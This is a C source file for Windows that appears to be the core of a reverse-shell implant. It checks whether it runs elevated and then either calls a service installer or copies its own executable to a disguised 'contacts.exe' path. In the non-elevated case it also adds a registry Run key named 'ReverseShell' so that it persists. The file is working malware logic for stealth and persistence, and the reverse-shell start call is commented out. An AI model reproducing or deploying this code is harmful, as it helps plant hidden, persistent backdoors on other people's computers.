#define COBJMACROS
#include <winsock2.h>
#include <stdio.h>
#include <winreg.h>

#include "service.c"

wchar_t destFileLocation[MAX_PATH];

TOKEN_ELEVATION_TYPE elevationType = TokenElevationTypeDefault;

void setProcessElevationType(){
    HANDLE hProcToken;

    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hProcToken);
    DWORD returnLenght = 0;
    GetTokenInformation(hProcToken, TokenElevationType, &elevationType, sizeof(elevationType), &returnLenght);
}

void moveFileToStealthLocation(char *currentPath){

    wchar_t wcCurrentPath[MAX_PATH];
    size_t convertedChars = 0;
    mbstowcs_s(&convertedChars, wcCurrentPath, MAX_PATH, currentPath, _TRUNCATE);
    _wrename(wcCurrentPath, destFileLocation);
}

int main(int argc, char** argv)
{
    setProcessElevationType();
    if (elevationType == TokenElevationTypeFull) {
        const wchar_t* windir = _wgetenv(L"WINDIR");
        const wchar_t* destLoc = L"\\System32\\drivers\\etc\\AAcontacts.exe";
        swprintf(destFileLocation, MAX_PATH, L"%ls%ls", windir, destLoc);

        createService();
    } else {
        const wchar_t* windir = _wgetenv(L"WINDIR");
        const wchar_t* destLoc = L"\\Users\\lab\\Contacts\\contacts.exe";
        swprintf(destFileLocation, MAX_PATH, L"%ls%ls", windir, destLoc);

        moveFileToStealthLocation(argv[0]);
        addValueToRegistry(HKEY_CURRENT_USER, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "ReverseShell", destFileLocation);
        // startReverseShell();
    }

    return 0;
}